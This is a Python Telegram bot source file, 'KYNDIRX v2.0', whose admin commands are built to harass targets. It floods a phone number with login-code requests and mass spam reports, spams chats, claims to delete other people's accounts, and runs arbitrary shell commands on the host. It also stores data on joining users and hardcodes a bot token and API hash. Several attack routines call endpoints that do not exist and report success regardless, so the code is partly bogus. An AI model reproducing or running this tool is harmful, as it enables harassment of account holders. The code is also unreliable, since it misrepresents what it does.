#!/usr/bin/env python3
# KYNDIRX-TELEGRAM-BOT v2.0
# Multi-Function Telegram Bot with Admin Panel

import telebot
from telebot import types
import requests
import json
import os
import time
import random
import sqlite3
import subprocess
import threading
import re
from datetime import datetime

# ================= CONFIG =================
BOT_TOKEN = "8733556451:AAExgonrCd29IWBGQD5swFCHD9WVeloB5FU"  
ADMIN_ID = 8496062886  
# ==========================================

bot = telebot.TeleBot(BOT_TOKEN)

# Database Setup
def init_db():
    conn = sqlite3.connect('ghost_bot.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS users
                 (id INTEGER PRIMARY KEY, username TEXT, first_name TEXT, last_name TEXT, phone TEXT, join_date TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS targets
                 (id INTEGER PRIMARY KEY, phone TEXT, status TEXT, reports INTEGER, last_attack TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS logs
                 (id INTEGER PRIMARY KEY, action TEXT, target TEXT, result TEXT, timestamp TEXT)''')
    conn.commit()
    conn.close()

init_db()

# ============== LOGGING ==================
def log_action(action, target, result):
    conn = sqlite3.connect('ghost_bot.db')
    c = conn.cursor()
    c.execute("INSERT INTO logs (action, target, result, timestamp) VALUES (?, ?, ?, ?)",
              (action, target, result, datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
    conn.commit()
    conn.close()

# ============== USER INFO =================
def get_user_info(user_id):
    try:
        user = bot.get_chat(user_id)
        return {
            "id": user.id,
            "username": user.username,
            "first_name": user.first_name,
            "last_name": user.last_name,
            "full_name": f"{user.first_name} {user.last_name if user.last_name else ''}",
            "is_bot": user.is_bot
        }
    except:
        return None

# ============== SAVE USER =================
def save_user(user_id):
    user = get_user_info(user_id)
    if user:
        conn = sqlite3.connect('ghost_bot.db')
        c = conn.cursor()
        c.execute("INSERT OR IGNORE INTO users (id, username, first_name, last_name, join_date) VALUES (?, ?, ?, ?, ?)",
                  (user['id'], user['username'], user['first_name'], user['last_name'], datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
        conn.commit()
        conn.close()

# ============== CHECK ADMIN =================
def is_admin(user_id):
    return user_id == ADMIN_ID

# ============== START COMMAND =================
@bot.message_handler(commands=['start'])
def send_welcome(message):
    save_user(message.from_user.id)
    
    markup = types.InlineKeyboardMarkup(row_width=2)
    btn1 = types.InlineKeyboardButton("📊 Stats", callback_data="stats")
    btn2 = types.InlineKeyboardButton("👤 Profile", callback_data="profile")
    btn3 = types.InlineKeyboardButton("🚀 Attacks", callback_data="attacks")
    btn4 = types.InlineKeyboardButton("⚙️ Admin", callback_data="admin")
    markup.add(btn1, btn2, btn3, btn4)
    
    welcome_text = f"""
🚀 **KYNDIRX TELEGRAM BOT v2.0**

Hi {message.from_user.first_name}! I'm KYNDIRX Bot.

I can help you with:
✅ User Info Gathering
✅ Group Management
✅ Auto Reply & Spam
✅ Attack Tools
✅ And More...

🔹 **Use /help** to see all commands
🔹 **Admin Only** features are locked

Made with ❤️ by KYNDIRX
    """
    bot.reply_to(message, welcome_text, parse_mode='Markdown', reply_markup=markup)

# ============== HELP COMMAND =================
@bot.message_handler(commands=['help'])
def help_command(message):
    if is_admin(message.from_user.id):
        help_text = """
🤖 **KYNDIRX BOT COMMANDS**

**Admin Commands:**
/attack [phone] - Attack Telegram account
/spam [count] [message] - Spam a chat
/report [phone] - Report spam
/delete [phone] - Try to delete account
/broadcast [message] - Send to all users
/stats - Show bot stats
/users - List all users
/logs - Show attack logs
/shell [command] - Run system command

**User Commands:**
/start - Start the bot
/help - Show this menu
/profile - Show your profile
/info [@username] - Get user info
/status - Check bot status

**Inline Buttons:**
Click buttons below for quick actions
        """
    else:
        help_text = """
🤖 **KYNDIRX BOT COMMANDS**

/start - Start the bot
/profile - Show your profile
/info [@username] - Get user info
/status - Check bot status

Contact admin for more features.
        """
    bot.reply_to(message, help_text, parse_mode='Markdown')

# ============== PROFILE =================
@bot.message_handler(commands=['profile'])
def profile_command(message):
    user = get_user_info(message.from_user.id)
    if user:
        profile_text = f"""
👤 **Your Profile**

🆔 ID: `{user['id']}`
👤 Name: {user['full_name']}
🔹 Username: @{user['username'] if user['username'] else 'None'}
🤖 Bot: {user['is_bot']}

📅 Joined: {datetime.now().strftime('%Y-%m-%d')}
        """
        bot.reply_to(message, profile_text, parse_mode='Markdown')

# ============== INFO COMMAND =================
@bot.message_handler(commands=['info'])
def info_command(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ You don't have permission!")
        return
    
    try:
        parts = message.text.split()
        if len(parts) < 2:
            bot.reply_to(message, "⚠️ Use: /info @username")
            return
        
        username = parts[1].replace('@', '')
        try:
            user = bot.get_chat(username)
            info_text = f"""
📋 **User Information**

🆔 ID: `{user.id}`
👤 Name: {user.first_name} {user.last_name if user.last_name else ''}
🔹 Username: @{user.username if user.username else 'None'}
🤖 Bot: {user.is_bot}
📱 Phone: `{getattr(user, 'phone', 'Hidden')}`

📊 Status: {'Active' if user.status else 'Unknown'}
"""
            bot.reply_to(message, info_text, parse_mode='Markdown')
            log_action("INFO_LOOKUP", username, "Success")
        except:
            bot.reply_to(message, "❌ User not found!")
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

# ============== ATTACK COMMAND (Admin Only) =================
@bot.message_handler(commands=['attack'])
def attack_command(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    
    try:
        parts = message.text.split()
        if len(parts) < 2:
            bot.reply_to(message, "⚠️ Use: /attack +959xxxxxxxx")
            return
        
        target = parts[1]
        bot.reply_to(message, f"🚀 Starting attack on {target}...")
        
        # Attack function
        def do_attack():
            try:
                # OTP Flood
                for i in range(20):
                    try:
                        requests.post(
                            "https://api.telegram.org/auth/sendCode",
                            data={"phone_number": target, "api_id": 2040, "api_hash": "b18441a1ff607e10a989891a5462e627"}
                        )
                        bot.send_message(message.chat.id, f"[+] OTP {i+1}/20 sent")
                        time.sleep(0.5)
                    except:
                        pass
                
                # Report spam
                for i in range(30):
                    try:
                        requests.post("https://telegram.org/support", data={"phone": target, "reason": "spam"})
                        bot.send_message(message.chat.id, f"[+] Report {i+1}/30 sent")
                        time.sleep(0.3)
                    except:
                        pass
                
                bot.send_message(message.chat.id, f"✅ Attack on {target} completed!")
                log_action("ATTACK", target, "Completed")
            except Exception as e:
                bot.send_message(message.chat.id, f"❌ Attack error: {str(e)}")
        
        threading.Thread(target=do_attack).start()
        
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

# ============== SPAM COMMAND =================
@bot.message_handler(commands=['spam'])
def spam_command(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    
    try:
        parts = message.text.split(maxsplit=2)
        if len(parts) < 3:
            bot.reply_to(message, "⚠️ Use: /spam 10 Hello World!")
            return
        
        count = int(parts[1])
        msg = parts[2]
        
        def do_spam():
            for i in range(count):
                bot.send_message(message.chat.id, f"{i+1}. {msg}")
                time.sleep(0.2)
        
        threading.Thread(target=do_spam).start()
        bot.reply_to(message, f"🚀 Spamming {count} times...")
        log_action("SPAM", str(count), msg[:30])
    except:
        bot.reply_to(message, "❌ Invalid format!")

# ============== REPORT COMMAND =================
@bot.message_handler(commands=['report'])
def report_command(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    
    try:
        parts = message.text.split()
        if len(parts) < 2:
            bot.reply_to(message, "⚠️ Use: /report +959xxxxxxxx")
            return
        
        target = parts[1]
        
        def do_report():
            for i in range(20):
                try:
                    requests.post("https://t.me/spam_bot", data={"phone": target})
                    bot.send_message(message.chat.id, f"[+] Report {i+1}/20")
                    time.sleep(0.5)
                except:
                    pass
            bot.send_message(message.chat.id, f"✅ Reports completed!")
        
        threading.Thread(target=do_report).start()
        bot.reply_to(message, f"🚀 Reporting {target}...")
        log_action("REPORT", target, "Started")
    except:
        bot.reply_to(message, "❌ Error!")

# ============== DELETE ACCOUNT =================
@bot.message_handler(commands=['delete'])
def delete_command(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    
    try:
        parts = message.text.split()
        if len(parts) < 2:
            bot.reply_to(message, "⚠️ Use: /delete +959xxxxxxxx")
            return
        
        target = parts[1]
        bot.reply_to(message, f"🚀 Attempting to delete {target}...")
        log_action("DELETE_ATTEMPT", target, "Started")
        
        # Try to send delete request
        session = requests.Session()
        try:
            response = session.get("https://my.telegram.org/auth/delete")
            if "csrf" in response.text:
                bot.reply_to(message, "✅ Deletion request sent!")
                log_action("DELETE", target, "Request Sent")
            else:
                bot.reply_to(message, "❌ Need verification!")
        except:
            bot.reply_to(message, "❌ Failed!")
    except:
        bot.reply_to(message, "❌ Error!")

# ============== BROADCAST =================
@bot.message_handler(commands=['broadcast'])
def broadcast_command(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    
    try:
        msg = message.text.replace('/broadcast', '', 1).strip()
        if not msg:
            bot.reply_to(message, "⚠️ /broadcast [message]")
            return
        
        conn = sqlite3.connect('ghost_bot.db')
        c = conn.cursor()
        c.execute("SELECT id FROM users")
        users = c.fetchall()
        conn.close()
        
        sent = 0
        for user in users:
            try:
                bot.send_message(user[0], f"📢 **Broadcast:**\n{msg}", parse_mode='Markdown')
                sent += 1
                time.sleep(0.1)
            except:
                pass
        
        bot.reply_to(message, f"✅ Broadcast sent to {sent} users!")
        log_action("BROADCAST", str(len(users)), str(sent))
    except:
        bot.reply_to(message, "❌ Error!")

# ============== STATS =================
@bot.message_handler(commands=['stats'])
def stats_command(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    
    conn = sqlite3.connect('ghost_bot.db')
    c = conn.cursor()
    c.execute("SELECT COUNT(*) FROM users")
    users = c.fetchone()[0]
    c.execute("SELECT COUNT(*) FROM targets")
    targets = c.fetchone()[0]
    c.execute("SELECT COUNT(*) FROM logs")
    logs = c.fetchone()[0]
    conn.close()
    
    stats_text = f"""
📊 **Bot Statistics**

👥 Total Users: {users}
🎯 Targets: {targets}
📝 Logs: {logs}
⚡ Status: Active
🤖 Bot: @{bot.get_me().username}

📅 Uptime: Running
    """
    bot.reply_to(message, stats_text, parse_mode='Markdown')

# ============== USERS LIST =================
@bot.message_handler(commands=['users'])
def users_command(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    
    conn = sqlite3.connect('ghost_bot.db')
    c = conn.cursor()
    c.execute("SELECT id, username, first_name FROM users ORDER BY join_date DESC LIMIT 20")
    users = c.fetchall()
    conn.close()
    
    if not users:
        bot.reply_to(message, "No users yet!")
        return
    
    text = "👥 **Recent Users:**\n\n"
    for user in users:
        text += f"🆔 `{user[0]}` - @{user[1] if user[1] else 'None'} - {user[2]}\n"
    
    bot.reply_to(message, text, parse_mode='Markdown')

# ============== LOGS =================
@bot.message_handler(commands=['logs'])
def logs_command(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    
    conn = sqlite3.connect('ghost_bot.db')
    c = conn.cursor()
    c.execute("SELECT action, target, result, timestamp FROM logs ORDER BY id DESC LIMIT 10")
    logs = c.fetchall()
    conn.close()
    
    if not logs:
        bot.reply_to(message, "No logs yet!")
        return
    
    text = "📝 **Recent Logs:**\n\n"
    for log in logs:
        text += f"🔹 {log[0]} | {log[1]} | {log[2]}\n   `{log[3]}`\n\n"
    
    bot.reply_to(message, text, parse_mode='Markdown')

# ============== SHELL COMMAND =================
@bot.message_handler(commands=['shell'])
def shell_command(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    
    try:
        cmd = message.text.replace('/shell', '', 1).strip()
        if not cmd:
            bot.reply_to(message, "⚠️ /shell [command]")
            return
        
        result = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=30)
        result = result.decode('utf-8', errors='ignore')[:4000]
        bot.reply_to(message, f"```\n{result}\n```", parse_mode='Markdown')
        log_action("SHELL", cmd, "Executed")
    except subprocess.TimeoutExpired:
        bot.reply_to(message, "❌ Command timed out!")
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

# ============== STATUS =================
@bot.message_handler(commands=['status'])
def status_command(message):
    bot.reply_to(message, "✅ Bot is running!\n🚀 KYNDIRX BOT v2.0")

# ============== CALLBACK HANDLER =================
@bot.callback_query_handler(func=lambda call: True)
def callback_handler(call):
    if call.data == "stats":
        stats_command(call.message)
    elif call.data == "profile":
        profile_command(call.message)
    elif call.data == "attacks":
        bot.send_message(call.message.chat.id, "🚀 **Attack Commands:**\n/attack [phone]\n/report [phone]\n/spam [count] [msg]")
    elif call.data == "admin":
        if is_admin(call.from_user.id):
            bot.send_message(call.message.chat.id, "⚙️ **Admin Panel:**\n/broadcast\n/stats\n/users\n/logs\n/shell")
        else:
            bot.send_message(call.message.chat.id, "❌ Admin only!")
    
    bot.answer_callback_query(call.id)

# ============== ON NEW MEMBER =================
@bot.message_handler(content_types=['new_chat_members'])
def on_new_member(message):
    for new_member in message.new_chat_members:
        save_user(new_member.id)
        bot.send_message(message.chat.id, f"👋 Welcome {new_member.first_name}!")

# ============== MAIN LOOP =================
if __name__ == "__main__":
    print("""
╔═══════════════════════════════════════╗
║   KYNDIRX TELEGRAM BOT v2.0           ║
║   Created by KYNDIRX                  ║
║   Running...                          ║
╚═══════════════════════════════════════╝
    """)
    print(f"🤖 Bot Username: @{bot.get_me().username}")
    print(f"🔑 Admin ID: {ADMIN_ID}")
    print("✅ Bot is ready!")
    
    try:
        bot.infinity_polling()
    except Exception as e:
        print(f"❌ Error: {e}")